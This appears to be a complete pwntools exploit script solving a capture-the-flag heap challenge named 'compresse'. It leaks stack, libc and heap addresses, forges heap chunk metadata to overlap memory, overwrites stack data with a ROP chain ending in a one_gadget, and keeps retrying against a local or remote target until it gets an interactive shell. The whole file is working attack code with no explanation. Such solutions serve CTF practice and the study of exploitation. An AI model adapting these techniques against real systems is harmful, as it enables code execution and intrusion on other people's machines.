from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./compresse_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p64(_data, endian)

global chall

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _flate(_data):
    _sendline(b'your choice: ', b'1')
    _send(b'to flate: ', _data)

def _deflate(_data):
    _sendline(b'your choice: ', b'2')
    _send(b'to deflate: ', _data)

def _new(_data):
    _sendline(b'your choice: ', b'3')
    _send(b'your note: ', _data)

def _edit(_data):
    _sendline(b'your choice: ', b'4')
    _send(b'your note: ', _data)

def _del():
    _sendline(b'your choice: ', b'5')

def _print():
    _sendline(b'your choice: ', b'6')

def _select(_idx):
    _sendline(b'your choice: ', b'7')
    _sendline(b'to select: ', str(_idx).encode())

def _exit():
    _sendline(b'your choice: ', b'8')

def main():
    global chall
    while(True):
        chall = conn()
        try:
            _flate(b'16a' + b'1' * 8)
            chall.recvuntil(b'a' * 16)
            _stack = int.from_bytes(chall.recv(6), 'little')
            _flate(b'24a' + b'1' * 8)
            chall.recvuntil(b'a' * 24)
            libc.address = int.from_bytes(chall.recv(6), 'little') - 0xad7e2
            log.info(f"Stack: {hex(_stack)}\nLibc: {hex(libc.address)}")
            _new(b'a' * 0x410)
            _new(b'b' * 0x410)
            _flate(str(0x200).encode() + b'a' + b'111')
            chall.recvuntil(b'a' * 0x200)
            _heap = int.from_bytes(chall.recv(6), 'little')
            log.info(f"Heap: {hex(_heap)}")
            _select(1)
            _edit(p(_stack - 0x2c0) * (0x410 >> 3))
            _select(0)
            _flate(str(0x200).encode() + b'a\x00')
            _gap = _heap - _stack + 0x2c0 - 0x430
            payload = p(0) + p((_gap | 1) & 0xffffffffffffffff) + p(_heap - 0x10) * 2
            payload += b'\x00' * (0xa0 - len(payload)) + p((_gap) & 0xffffffffffffffff) + p(0x420) + p(_heap - 0x4d0) * 2
            _edit(payload)
            _select(0)
            log.info(f"Target: {hex(_stack - 0x2c0)}")
            _flate(b'\x00' * 0x10 + p(0) + p((_gap | 1) & 0xffffffffffffffff) + p(_heap - 0x10) * 4)
            log.info(f"Break: {hex(0xab010 + libc.address)}")
            _del()
            _flate(str(0x1b8).encode() + b'a' + b'1\x201\x046\x00' + b'\x00' * 6 + p(0) + p(0x421) + p(libc.address + 0x203b20) * 2)
            _flate(str(0x1b0).encode() + b'a' + b'1\x201\x045\x00' + b'\x00' * 6 + p(0) + p(0x421) + p(libc.address + 0x203b20) * 2)
            _new(b'a' * 0x10)
            _pop_rbx_r12_rbp = libc.address + 0x2a771
            one_gadget = libc.address + 0xef4ce
            ROP = p(0x204800) + p(_pop_rbx_r12_rbp) + p(0) * 2 + p(_heap) + p(one_gadget)
            _flate(str(0x200).encode() + b'a\x00\x00')
            _edit(ROP)
            if(b'Enter your' in chall.recv(timeout = 2)):
                chall.close()
                continue
            chall.sendline(b'ls')
            chall.recvline()
            chall.recvline()
            check()
        except:
            chall.close()
    check()

if __name__ == "__main__":
    main()
